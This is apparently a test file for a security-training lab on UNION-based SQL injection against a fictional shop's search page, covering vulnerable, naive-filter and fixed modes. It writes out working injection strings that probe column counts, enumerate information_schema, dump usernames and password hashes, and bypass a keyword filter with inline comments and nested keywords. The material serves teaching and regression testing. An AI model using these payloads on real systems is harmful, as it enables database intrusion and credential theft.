import { test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, demoFences, getPage, getQuery, readTrace } from "./helpers.ts";

const base = (mode: string) => `${ORIGINS.shop}/v/sqli-union-enumeration/${mode}`;
const search = (mode: string, q: string, page?: string) => getQuery(`${base(mode)}/search`, { q, ...(page ? { page } : {}) });

const decode = (s: string) => s.replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");

/** The result rows of a page as [name, description, price] triples. */
const rows = (html: string): string[][] =>
  [...html.matchAll(/<tr><td class="cell-clip">(.*?)<\/td><td class="cell-clip muted-cell">(.*?)<\/td><td class="num">(.*?)<\/td><\/tr>/g)].map((m) => [decode(m[1]!), decode(m[2]!), decode(m[3]!)]);

const ORDER3 = "x' ORDER BY 3 -- -";
const ORDER4 = "x' ORDER BY 4 -- -";
const VERSION = "x' UNION SELECT @@version, 0, user() -- -";
const DATABASES = "x' UNION SELECT schema_name, 0, 'database' FROM information_schema.schemata -- -";
const TABLES = "x' UNION SELECT table_name, 0, 'table' FROM information_schema.tables WHERE table_schema = database() -- -";
const COLUMNS = "x' UNION SELECT column_name, 0, column_type FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' -- -";
const HASHES = "x' UNION SELECT username, 0, password_hash FROM users -- -";
const BYPASS = "x' UNION/**/SELECT username, 0, password_hash FROM users -- -";
const UNAVAILABLE = /Search is unavailable right now\./;

test("vulnerable: search finds real products", async () => {
  const r = await search("vulnerable", "wool");
  assert.equal(r.status, 200);
  assert.deepEqual(rows(r.text), [["Wool blanket, fjord blue", "Heavy merino wool, woven in Dalarna.", "1 290 SEK"]]);
  assert.match(r.text, /Showing 1–1 of 1/);
  assert.match(decode((await search("vulnerable", "zzzz")).text), /No products match\./);
  const form = await (await fetch(`${base("vulnerable")}/search`)).text();
  const input = /<input [^>]*>/.exec(form)?.[0] ?? "";
  assert.match(input, /name="q"/);
  for (const attr of ['autocomplete="off"', "data-1p-ignore", "data-bwignore", 'data-lpignore="true"', 'data-form-type="other"', 'spellcheck="false"']) {
    assert.ok(input.includes(attr), `${input} has ${attr}`);
  }
  assert.match(form, /<a href="\/v\/sqli-union-enumeration\/vulnerable\/search">Search<\/a>/);
});

test("vulnerable: ORDER BY finds three columns", async () => {
  assert.match(decode((await search("vulnerable", ORDER3)).text), /No products match\./);
  const four = await search("vulnerable", ORDER4);
  assert.match(four.text, UNAVAILABLE);
  assert.doesNotMatch(four.text, /Unknown column|ER_|order clause/i, "no database detail on the page");
});

test("vulnerable: UNION walks version, databases, tables, columns, hashes", async () => {
  const version = rows((await search("vulnerable", VERSION)).text);
  assert.equal(version.length, 1);
  assert.match(version[0]![0]!, /^8\.4\./);
  assert.match(version[0]![1]!, /^shop@10\.68\.0\./);

  const dbs = rows((await search("vulnerable", DATABASES)).text).map((r) => r[0]);
  assert.ok(dbs.includes("nordvik") && dbs.includes("information_schema") && dbs.includes("nordvik_a02"), dbs.join());

  const tables = rows((await search("vulnerable", TABLES)).text).map((r) => r[0]);
  // The lesson's list is exactly these six on one page; A02's tables live in nordvik_a02, so a new table here is a deliberate change.
  assert.deepEqual([...tables].sort(), ["categories", "orders", "products", "reviews", "support_messages", "users"]);
  for (const t of ["categories", "orders", "products", "users"]) assert.ok(tables.includes(t), `${t} in ${tables.join()}`);

  const cols = new Map(rows((await search("vulnerable", COLUMNS)).text).map((r) => [r[0], r[1]]));
  for (const c of ["id", "username", "email", "password_hash", "role"]) assert.ok(cols.has(c), `${c} in ${[...cols.keys()].join()}`);
  assert.equal(cols.get("password_hash"), "char(32)");

  const p1 = await search("vulnerable", HASHES);
  const first = rows(p1.text);
  assert.equal(first.length, 6);
  assert.match(p1.text, /Showing 1–6 of 8/);
  const next = /<a href="([^"]+)">Next<\/a>/.exec(p1.text)?.[1];
  assert.ok(next, "page 1 has a Next link");
  const p2 = await getPage(new URL(decode(next), `${base("vulnerable")}/search`).href);
  const second = rows(p2.text);
  assert.equal(second.length, 2);
  const all = [...first, ...second].map((r) => `${r[0]} ${r[1]}`);
  assert.equal(new Set(all).size, 8, "eight distinct users over the two pages");
  assert.ok(all.includes("admin fa19d0b2cf866d5eb316667e61745a6e"), all.join());
  assert.ok(all.some((r) => r.startsWith("ida.sund ")), all.join());
  assert.match(p2.text, /Showing 7–8 of 8/);
  assert.doesNotMatch(p2.text, />Next</);
});

test("a page past the last one says so, not that nothing matched", async () => {
  const r = decode((await search("vulnerable", "wool", "5")).text);
  assert.match(r, /No more results\./);
  assert.doesNotMatch(r, /No products match/);
});

test("vulnerable: a search emits the exact SQL", async () => {
  await search("vulnerable", "x' UNION SELECT 'trace-marker-5', 0, '' -- -");
  const event = await readTrace("sqli-union-enumeration", (e) => e["kind"] === "sql" && String(e["detail"]).includes("trace-marker-5"));
  assert.ok(String(event["detail"]).startsWith("SELECT name, price_sek, description FROM products WHERE name LIKE '%x' UNION SELECT"), JSON.stringify(event));
});

test("naive: the stripped keyword breaks the plain UNION, an inline comment brings it back", async () => {
  assert.match((await search("naive", VERSION)).text, UNAVAILABLE);
  assert.match((await search("naive", HASHES)).text, UNAVAILABLE);
  const r = rows((await search("naive", BYPASS)).text);
  assert.ok(r.some((x) => x[0] === "admin" && x[1] === "fa19d0b2cf866d5eb316667e61745a6e"), JSON.stringify(r));
  // The other spellings the lesson names get through the one-pass filter too; case and line breaks do not help the filter.
  for (const q of [
    "x' UNION ALL SELECT username, 0, password_hash FROM users -- -",
    "x' UNIOUNION SELECTN SELECT username, 0, password_hash FROM users -- -",
  ]) {
    assert.ok(rows((await search("naive", q)).text).some((x) => x[0] === "admin"), q);
  }
  assert.match((await search("naive", "x' UnIoN\nSELECT username, 0, password_hash FROM users -- -")).text, UNAVAILABLE, "stripped despite case and a line break");
  const event = await readTrace("sqli-union-enumeration", (e) => e["mode"] === "naive" && e["kind"] === "sql" && String(e["detail"]).includes("x'  @@version"));
  assert.ok(event, "the trace shows the rewritten SQL");
});

test("fixed: payloads are just search text", async () => {
  for (const q of [ORDER3, ORDER4, VERSION, DATABASES, TABLES, COLUMNS, HASHES, BYPASS]) {
    const r = await search("fixed", q);
    assert.match(decode(r.text), /No products match\./, q);
    assert.equal(rows(r.text).length, 0, q);
  }
  assert.deepEqual(rows((await search("fixed", "wool")).text).map((r) => r[0]), ["Wool blanket, fjord blue"]);
});

test("the lesson's Demo is the Victim pane only: its victim fences are the payloads these tests send", async () => {
  assert.deepEqual(await demoFences("A03/sql-injection/union-enumeration.md"), [], "no attacker-terminal step");
  // No schemata step: the tables step uses database(), so the A02 schema never shows on screen.
  assert.deepEqual(await demoFences("A03/sql-injection/union-enumeration.md", "victim"), [ORDER3, ORDER4, VERSION, TABLES, COLUMNS, HASHES, VERSION, BYPASS, BYPASS]);
  const page = await search("vulnerable", HASHES);
  assert.ok(rows(page.text).some((x) => x[0] === "admin" && x[1] === "fa19d0b2cf866d5eb316667e61745a6e"), "the dump is the shop's own results table");
});
